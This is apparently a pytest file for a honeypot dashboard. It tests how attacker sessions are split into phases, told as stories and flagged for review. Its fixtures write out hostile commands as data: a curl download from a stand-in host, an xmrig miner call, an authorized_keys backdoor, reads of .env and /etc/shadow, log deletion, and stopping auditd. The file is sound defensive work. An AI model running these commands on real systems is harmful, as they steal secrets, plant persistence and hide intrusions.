"""What the dashboard says of a visit: the choice of what to look at, and the story of a session."""

import time

import pytest

from ssh_ai_honeypot.analysis import analyse
from ssh_ai_honeypot.dashboard import data, story


def visit(store, sid, *lines, ip="203.0.113.9", ago=3600, step=9, ended=True, tries=0, user="root"):
    start = time.time() - ago
    store.open_session(sid, ip, 1, started=start)
    for _ in range(tries):
        store.add_auth(sid, "password", user, "no", ts=start)
    store.add_auth(sid, "password", user, "yes", None, True, ts=start)
    for i, line in enumerate(lines, 1):
        store.add_command(sid, "shell", line, 0, "local", 1.0, "out", start + i * step)
    end = start + (len(lines) + 1) * step
    store.update_session(sid, username=user, ended=end if ended else None, end_reason="closed" if ended else None)  # fmt: skip


@pytest.mark.parametrize(("line", "phase"), [("id", "look"), ("cat /srv/app/.env", "secrets"), ("mysql -h db01 -e 'show tables'", "database"), ("ssh deploy@web02", "move"), ("curl http://x.example/a -o a", "tools"), ("./xmrig -o stratum+tcp://pool.example:3333", "impact"), ("echo k >> ~/.ssh/authorized_keys", "stay"), ("echo mysqlish", ""), ("", ""), ("/bin/busybox TSUNAMI", "test"), ("systemd-detect-virt", "test"), ("python3 --version", "look"), ("ssh -V", "look"), ("chmod 644 a", ""), ("cat /etc/crontab", ""), ("rm -rf /var/log/auth.log", "hide"), ("systemctl stop auditd", "disarm")])  # fmt: skip
def test_phases(line, phase):
    assert story.phase_of(line) == phase


def test_the_story_of_a_theft(store):
    visit(store, "a", "id", "ls -la /srv", "cat /srv/app/.env", "echo ok", "mysql -h db01 -e 'show tables'", "exit", tries=2, user="deploy")  # fmt: skip
    told = story.chapters(analyse(store, "a"))
    assert [c["key"] for c in told] == ["arrival.in", "phase.look", "phase.secrets", "phase.database", "end.exit"]  # fmt: skip
    assert told[0]["count"] == 2 and told[0]["user"] == "deploy"
    assert [x["text"] for x in told[2]["lines"]] == ["cat /srv/app/.env", "echo ok"]
    assert round(told[2]["at"]) == 27 and round(told[-1]["at"]) == 63


def test_a_story_stays_short(store):
    visit(store, "a", *["id", "ssh a@b"] * 60, ended=False)
    told = story.chapters(analyse(store, "a"))
    assert len(told) <= story.MAX_CHAPTERS + 1 and sum(c["count"] for c in told if c["key"].startswith("phase.")) == 120  # fmt: skip
    assert not told[-1]["key"].startswith("end.")


def test_a_site_has_no_door(store):
    store.open_session("a", "203.0.113.9", 1, sensor="web01-http", protocol="http")
    store.add_command("a", "http", "GET /", 200, "local", 1.0, "")
    assert story.chapters(analyse(store, "a"))[0]["key"] == "arrival.web"


def test_somebody_who_never_came_in(store):
    store.open_session("a", "203.0.113.9", 1)
    store.add_auth("a", "password", "root", "x")
    store.update_session("a", ended=time.time() + 1, end_reason="too many attempts")
    assert [c["key"] for c in story.chapters(analyse(store, "a"))] == ["arrival.out", "end.tries"]


def test_the_command_to_quote():
    assert story.telling(["id", "cat /srv/.env", "exit"]) == "cat /srv/.env"
    assert story.telling(["foo", "bar"]) == "bar" and story.telling([]) == ""


def test_what_deserves_a_look(store):
    visit(store, "noise", "uname -a", ago=600)
    visit(store, "miner1", "./xmrig -o stratum+tcp://pool.example:3333", ago=900)
    visit(store, "miner2", "./xmrig -o stratum+tcp://pool.example:3333", ago=1800)
    visit(store, "thief", "cat /etc/shadow", ago=2700)
    visit(store, "now", "cat /etc/shadow", ago=30, ended=False)
    store.open_session("scan", "203.0.113.10", 1, started=time.time() - 50)
    seen = data.watch(store, {"miner1": "C1", "miner2": "C1"})
    assert [(s["id"], s["alike"]) for s in seen["found"]] == [("miner1", 1), ("thief", 0)]
    assert seen["total"] == 6 and seen["rest"] == 2 and seen["silent"] == 1
    assert not {"noise", "now"} & {s["id"] for s in seen["found"]}


def test_a_planted_account_is_always_worth_a_look(store):
    visit(store, "a", "id")
    store.db.execute("INSERT INTO lure_uses(session_id,ts,lure,action) VALUES('a',?,'backup-account','login')", (time.time(),))  # fmt: skip
    assert [s["reasons"][0] for s in data.watch(store, {})["found"]] == ["lure"]


def test_rhythm_stays_inside_its_box():
    assert story.rhythm([-5, 0, 90, 9999], 180) == "M0.5 2V14M50.0 2V14M99.5 2V14"
    assert story.rhythm([1], 0) == "M0.5 2V14" and story.rhythm([], 180) == ""
    assert len(story.rhythm([i / 100 for i in range(100_000)], 180)) < 8000


def test_a_quiet_decoy_is_reported(store, settings):
    assert data.health(store, settings) == []
    store.db.execute("INSERT INTO sensors(name,secret,created,last_seen) VALUES('files01','x',0,?)", (time.time() - 2 * 86400,))  # fmt: skip
    assert [(h["key"], h["value"]) for h in data.health(store, settings)] == [("health.silent", "files01")]  # fmt: skip


def test_what_was_not_read_is_not_called_ordinary(store, monkeypatch):
    monkeypatch.setattr(data, "MAX_WATCHED", 3)
    for i in range(5):
        visit(store, f"s{i}", "uname -a", ago=600 + i)
    store.open_session("scan", "203.0.113.10", 1, started=time.time() - 50)
    seen = data.watch(store, {})
    assert (seen["unread"], seen["rest"], seen["silent"], seen["total"]) == (2, 4, 1, 6)


def test_a_finished_visit_is_read_once(store, monkeypatch):
    visit(store, "done", "cat /etc/shadow", ago=600)
    visit(store, "now", "cat /etc/shadow", ago=60, ended=False)
    read, real = [], data.enrich
    monkeypatch.setattr(data, "enrich", lambda st, rows: read.append([s["id"] for s in rows]) or real(st, rows))  # fmt: skip
    memory: dict = {}
    first = data.watch(store, {}, memory)
    assert [s["id"] for s in data.watch(store, {}, memory)["found"]] == [s["id"] for s in first["found"]] == ["done"]  # fmt: skip
    assert read == [["now", "done"], ["now"]]
    store.delete_session("done")
    assert not data.watch(store, {}, memory)["found"]
